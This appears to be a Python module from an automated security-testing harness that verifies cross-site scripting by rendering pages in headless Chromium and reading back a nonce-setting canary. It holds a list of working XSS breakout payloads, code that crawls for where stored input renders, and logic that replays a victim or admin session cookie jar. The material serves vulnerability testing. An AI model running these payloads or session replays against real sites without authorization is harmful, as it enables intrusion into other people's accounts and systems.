#!/usr/bin/env python3
"""Channel 4: the BROWSER execution channel (headless-DOM XSS verification).

The response-body channel can only see a payload *reflected as text*. It cannot tell a
page that echoes `<script>...</script>` as inert, escaped text (safe) apart from one that
actually RUNS it (a real XSS). Those look identical in the HTTP body. The only way to tell
them apart is to put the response in a real browser and observe whether the script executed.

This module is that observer. It:

  1. loads a URL in a real headless Chromium (optionally with the victim's cookies),
  2. lets the page's JS run,
  3. reads back a single global, `window.__XSS_CANARY`, which our payloads set to an
     attacker-chosen NONCE *only if the injected script actually executed*.

That makes the browser signal admissible like every other channel:
  * attacker-establishable -- the nonce is a value WE chose; a page we did not inject into
    cannot produce it;
  * effect-based           -- it proves CODE EXECUTION, not the server's self-report nor a
    mere reflection of our text;
  * differential           -- a benign control string sets nothing, so the referee still
    decides CONFIRMED only on (exploit fires, control silent).

The harness OWNS the payload vectors (XSS_VECTORS) exactly as it owns the OOB listener URL:
the model/agent chooses WHERE to inject and WHERE the payload surfaces (the render URL); the
dangerous "what counts as execution" stays fixed here. If Playwright/Chromium is unavailable
the channel reports itself unavailable and the referee returns MISSED -- never a fabricated
pass.
"""
from __future__ import annotations

import re
import subprocess
from typing import Optional

# The fixed global an executed payload sets to our nonce. Reading it back == proof of execution.
CANARY_GLOBAL = "__XSS_CANARY"

# A generic sweep of injection-context breakouts. Each, IF it executes, assigns our nonce to
# window.__XSS_CANARY. Not target-specific: these are the standard HTML/JS contexts (raw body,
# attribute breakout, tag breakout, SVG/IMG/BODY handlers, srcdoc, javascript: URI). The {N}
# placeholder is replaced with the nonce as a JS string literal.
# Event-handler vectors FIRST: they execute when inserted via innerHTML / v-html (the common SPA
# stored-XSS sink, where a bare <script> does NOT run). Script-tag + javascript: variants follow for
# document-write / reflected contexts. Ordering makes stored XSS confirm on the first vector or two.
XSS_VECTORS = [
    "<img src=x onerror=window.{G}={N}>",
    "\"><img src=x onerror=window.{G}={N}>",
    "'><img src=x onerror=window.{G}={N}>",
    "<svg onload=window.{G}={N}>",
    "<svg/onload=window.{G}={N}>",
    "'><svg onload=window.{G}={N}>",
    "<body onload=window.{G}={N}>",
    "<details open ontoggle=window.{G}={N}>",
    "<iframe srcdoc=\"&lt;script&gt;parent.window.{G}={N}&lt;/script&gt;\"></iframe>",
    "<script>window.{G}={N}</script>",
    "\"><script>window.{G}={N}</script>",
    "'><script>window.{G}={N}</script>",
    "</script><script>window.{G}={N}</script>",
    "javascript:window.{G}={N}",
]


def xss_vectors(nonce: str) -> list[str]:
    """The vector sweep with the nonce baked in. Each sets window.__XSS_CANARY = '<nonce>'
    on execution, so a single read tells us if ANY context broke out."""
    lit = "'" + re.sub(r"[^A-Za-z0-9]", "", nonce) + "'"   # safe JS string literal
    return [v.format(G=CANARY_GLOBAL, N=lit) for v in XSS_VECTORS]


def _read_id(base: str, template: str, i: int, jar: Optional[str], timeout: int) -> str:
    path = template.replace("{id}", str(i))
    args = ["curl", "-s", "--max-time", str(timeout)]
    if jar:
        args += ["-b", jar]
    args.append(base.rstrip("/") + (path if path.startswith("/") else "/" + path))
    try:
        return subprocess.run(args, capture_output=True, text=True, timeout=timeout + 3).stdout or ""
    except Exception:
        return ""


def locate_id(base: str, template: str, nonce: str, *, jar: Optional[str] = None,
              id_max: Optional[int] = None, timeout: int = 6) -> Optional[str]:
    """Resolve the server-assigned id of a just-stored item. Many CMSes store an item behind an
    `/item/<id>` read endpoint but return no id from the create call, so the render URL (which needs
    that id) is only discoverable by SCANNING for OUR nonce. We scan high->low and return the FIRST
    (= most recently assigned) id whose stored content carries the nonce. We just created the item,
    so it sits near the top and is found in the first few reads -- robust to GAPPED id spaces (a
    seed range + a user range), unlike a contiguity-assuming binary search. Generic for id stores."""
    want = re.sub(r"[^A-Za-z0-9]", "", nonce)
    hi = id_max or 256
    for i in range(hi, 0, -1):
        if want in re.sub(r"[^A-Za-z0-9]", "", _read_id(base, template, i, jar, timeout)):
            return str(i)
    return None


_HREF = re.compile(r'''(?:href|src)\s*=\s*["']([^"'#>]+)''', re.I)


def _get_hb(base: str, url: str, jar: Optional[str], timeout: int) -> tuple[str, str]:
    """GET returning (headers, body) so we can tell an HTML render surface from a JSON API."""
    full = url if url.startswith("http") else base.rstrip("/") + (url if url.startswith("/") else "/" + url)
    args = ["curl", "-s", "-i", "--path-as-is", "--max-time", str(timeout)]
    if jar:
        args += ["-b", jar]
    try:
        out = subprocess.run([*args, full], capture_output=True, text=True, timeout=timeout + 3).stdout
    except Exception:
        return "", ""
    sep = "\r\n\r\n" if "\r\n\r\n" in out else "\n\n"
    head, _, body = out.partition(sep)
    return head, body


def find_render_surface(base: str, nonce: str, *, jar: Optional[str] = None,
                        nouns: Optional[list] = None, id_val: Optional[str] = None,
                        seeds: Optional[list] = None, max_pages: int = 60, timeout: int = 6) -> Optional[str]:
    """After a nonce-tagged value is STORED, find the GET page that DISPLAYS it as HTML (the render
    surface a stored XSS needs). The surface is one of a finite set of patterns relative to the write
    endpoint -- self/list/CRUD-read/admin-view -- or reachable by following links; so we probe the
    pattern set and do a bounded link-crawl, returning the first text/html page that contains the nonce.
    Deterministic and generic (no per-site table); the LLM tier is the fallback when this returns None."""
    import urllib.parse as _u
    want = re.sub(r"[^A-Za-z0-9]", "", nonce)
    origin = "{0.scheme}://{0.netloc}".format(_u.urlsplit(base))
    cands: list[str] = []
    for n in (nouns or []):
        n = n.strip("/").split("/")[-1].rstrip("s")
        if not n:
            continue
        cands += [f"/{n}", f"/{n}s", f"/{n}/list", f"/{n}/index", f"/{n}/all", f"/{n}/view",
                  f"/jotter/{n}", f"/content/{n}", f"/{n}/detail"]
        if id_val:
            cands += [f"/{n}/{id_val}", f"/{n}?id={id_val}", f"/{n}/view?id={id_val}",
                      f"/{n}/detail/{id_val}", f"/view/{n}/{id_val}", f"/{n}/show/{id_val}",
                      f"/{n}/{id_val}.html", f"/jotter/{n}?id={id_val}", f"/content/{n}?id={id_val}"]
    cands += ["/", "/index", "/index.html", "/home", "/list", "/guestbook", "/comments", "/posts", "/articles"]
    cands += (seeds or [])
    queue = list(dict.fromkeys(c for c in cands if c))
    seen: set = set()
    pages = 0
    while queue and pages < max_pages:
        url = queue.pop(0)
        key = url.split("#")[0]
        if key in seen:
            continue
        seen.add(key)
        pages += 1
        head, body = _get_hb(base, url, jar, timeout)
        is_html = "text/html" in head.lower()
        if is_html and want in re.sub(r"[^A-Za-z0-9]", "", body or ""):
            return url
        if is_html and pages < max_pages:        # follow same-origin links (bounded)
            for m in _HREF.finditer(body or ""):
                href = m.group(1).strip()
                if href.startswith(("mailto:", "javascript:", "tel:", "data:")):
                    continue
                if href.startswith("http") and origin not in href:
                    continue
                path = _u.urlsplit(href).path if href.startswith("http") else (href if href.startswith("/") else "/" + href.lstrip("./"))
                if path and path.split("#")[0] not in seen and not re.search(r"\.(css|js|png|jpe?g|gif|svg|woff2?|ico|map)$", path, re.I):
                    queue.append(path)
    return None


def _jar_to_cookies(jar_path: str, base: str) -> list[dict]:
    """Parse a Netscape cookie jar (what curl -c writes) into Playwright cookie dicts, so the
    browser can render a page AS the logged-in victim/admin -- the same session the injector used.
    Emits url-based cookies (name+value+url), the most robust form Playwright accepts."""
    cookies: list[dict] = []
    try:
        with open(jar_path) as f:
            for line in f:
                line = line.rstrip("\n")
                if not line.strip():
                    continue
                if line.startswith("#"):
                    # curl marks HttpOnly cookies with a "#HttpOnly_" prefix -- keep only those
                    if not line.startswith("#HttpOnly_"):
                        continue
                    line = line[len("#HttpOnly_"):]
                parts = line.split("\t")
                if len(parts) != 7:
                    continue
                _domain, _flag, _path, _secure, _exp, name, value = parts
                name, value = name.strip(), value.strip()
                if not name:
                    continue
                cookies.append({"name": name, "value": value, "url": base.rstrip("/")})
    except OSError:
        pass
    return cookies


class BrowserChannel:
    """Context manager wrapping one long-lived headless Chromium. Launch is expensive, so the
    pipeline opens ONE channel per run and reuses it across every XSS probe."""

    def __init__(self, enabled: bool = True):
        self._pw = None
        self._browser = None
        self.error = ""
        self.default_rewrite: Optional[list] = None   # set by the pipeline from the discovered API origin
        if not enabled:
            self.error = "disabled"
            return
        try:
            from playwright.sync_api import sync_playwright
            self._pw = sync_playwright().start()
            # --disable-web-security: this is an ORACLE browser, not a victim. Many test SPAs
            # hardcode an API origin different from the serving host; combined with request
            # rerouting (read_canary rewrite=), disabling the same-origin policy lets the SPA
            # reach its rerouted backend. It does NOT affect XSS validity -- injected JS still
            # only runs if it genuinely executes in the DOM.
            self._browser = self._pw.chromium.launch(args=[
                "--no-sandbox", "--disable-dev-shm-usage", "--disable-web-security",
                "--disable-features=IsolateOrigins,site-per-process,BlockInsecurePrivateNetworkRequests",
            ])
        except Exception as e:                       # not installed / no chromium / launch failed
            self.error = f"{type(e).__name__}: {e}"
            self._cleanup()

    @property
    def available(self) -> bool:
        return self._browser is not None

    def _cleanup(self):
        try:
            if self._browser:
                self._browser.close()
        except Exception:
            pass
        try:
            if self._pw:
                self._pw.stop()
        except Exception:
            pass
        self._browser = self._pw = None

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        self._cleanup()

    def read_canary(self, url: str, *, jar: Optional[str] = None, base: str = "",
                    wait_ms: int = 1500, timeout_ms: int = 8000,
                    rewrite: Optional[list] = None) -> Optional[str]:
        """Navigate to `url`, let scripts run, and return window.__XSS_CANARY (or None). With a
        cookie `jar` the page renders as that session (authenticated stored-XSS surfaces).

        `rewrite` is a list of (from_origin, to_origin): many SPAs hardcode an API origin in the
        bundle (e.g. http://localhost:8443) that differs from where the app is actually served
        (http://localhost:18443). Left as-is, every XHR is connection-refused and the app bounces
        to /login, so the stored payload never renders. Rewriting the origin to the serving host
        is a GENERIC fix -- it reroutes the SPA's own calls to the reachable backend."""
        if not self.available:
            return None
        rewrite = rewrite or self.default_rewrite
        ctx = page = None
        try:
            ctx = self._browser.new_context(ignore_https_errors=True)
            if rewrite:
                def _route(route):
                    u = route.request.url
                    for frm, to in rewrite:
                        if frm and u.startswith(frm):
                            try:
                                route.continue_(url=to + u[len(frm):])
                                return
                            except Exception:
                                break
                    try:
                        route.continue_()
                    except Exception:
                        pass
                try:
                    ctx.route("**/*", _route)
                except Exception:
                    pass
            if jar:
                cookies = _jar_to_cookies(jar, base or url)
                if cookies:
                    try:
                        ctx.add_cookies(cookies)
                    except Exception:
                        pass
            page = ctx.new_page()
            # swallow the page's own dialogs/errors so a noisy target can't hang us
            page.on("dialog", lambda d: d.dismiss())
            try:
                page.goto(url, wait_until="load", timeout=timeout_ms)
            except Exception:
                # even a nav error can leave scripts that already ran; still try to read back
                pass
            page.wait_for_timeout(wait_ms)
            val = page.evaluate(f"() => window.{CANARY_GLOBAL} ?? null")
            return val if isinstance(val, str) else (str(val) if val is not None else None)
        except Exception:
            return None
        finally:
            try:
                if ctx:
                    ctx.close()
            except Exception:
                pass

    def executed(self, url: str, nonce: str, *, jar: Optional[str] = None, base: str = "",
                 wait_ms: int = 1500, rewrite: Optional[list] = None) -> bool:
        """True iff the canary global equals OUR nonce after rendering -- i.e. the injected
        script actually executed in the DOM."""
        want = re.sub(r"[^A-Za-z0-9]", "", nonce)
        got = self.read_canary(url, jar=jar, base=base, wait_ms=wait_ms, rewrite=rewrite)
        return got is not None and want in got
